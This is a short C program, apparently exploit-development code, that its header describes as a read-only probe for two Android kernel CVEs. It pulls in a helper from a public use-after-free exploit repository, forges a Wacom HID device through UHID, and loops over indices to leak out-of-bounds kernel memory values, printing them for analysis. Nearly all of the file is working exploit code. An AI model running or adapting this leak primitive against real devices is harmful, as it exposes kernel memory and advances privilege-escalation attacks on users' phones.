/*
 * READ-ONLY CVE-2026-98499 / CVE-2026-99491 applicability probe for a new
 * 6.12 Android build. Reuses the leak_word() UHID anchor helper from cl0925's
 * public port. This program only creates a forged Wacom HID anchor, asks the
 * kernel to probe it, and reads EV_MSC/MSC_SERIAL from the new evdev node.
 * It does not create a sibling pair, trigger the UAF, or write kernel memory.
 */
#define _GNU_SOURCE
#include <dirent.h>
#include <errno.h>
#include <linux/input.h>
#include <linux/uhid.h>
#include <sched.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <fcntl.h>
#include <signal.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

static long now_ms(void)
{
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return ts.tv_sec * 1000L + ts.tv_nsec / 1000000L;
}

#include "../repos/cl0925-CVE-2026-99491/tools/w61258/W61258_uaf_write.inc"

int main(int argc, char **argv)
{
    unsigned index = argc > 1 ? (unsigned)strtoul(argv[1], NULL, 0) : 2288;
    unsigned end = argc > 2 ? (unsigned)strtoul(argv[2], NULL, 0) : index;
    setvbuf(stdout, NULL, _IONBF, 0);
    printf("read-only Wacom ToolSerial OOB probe: uid=%u euid=%u indices=%u..%u\n",
           (unsigned)getuid(), (unsigned)geteuid(), index, end);
    for (unsigned i = index; i <= end; i++) {
        unsigned v = 0;
        int rc = leak_word(i, &v);
        printf("RESULT idx=%u rc=%d val=%#010x", i, rc, v);
        if (rc == 0) {
            unsigned low = v & 0x1fffffU;
            printf(" low21=%#x", low);
        }
        printf("\n");
    }
    printf("READ_ONLY_PROBE_DONE\n");
    return 0;
}
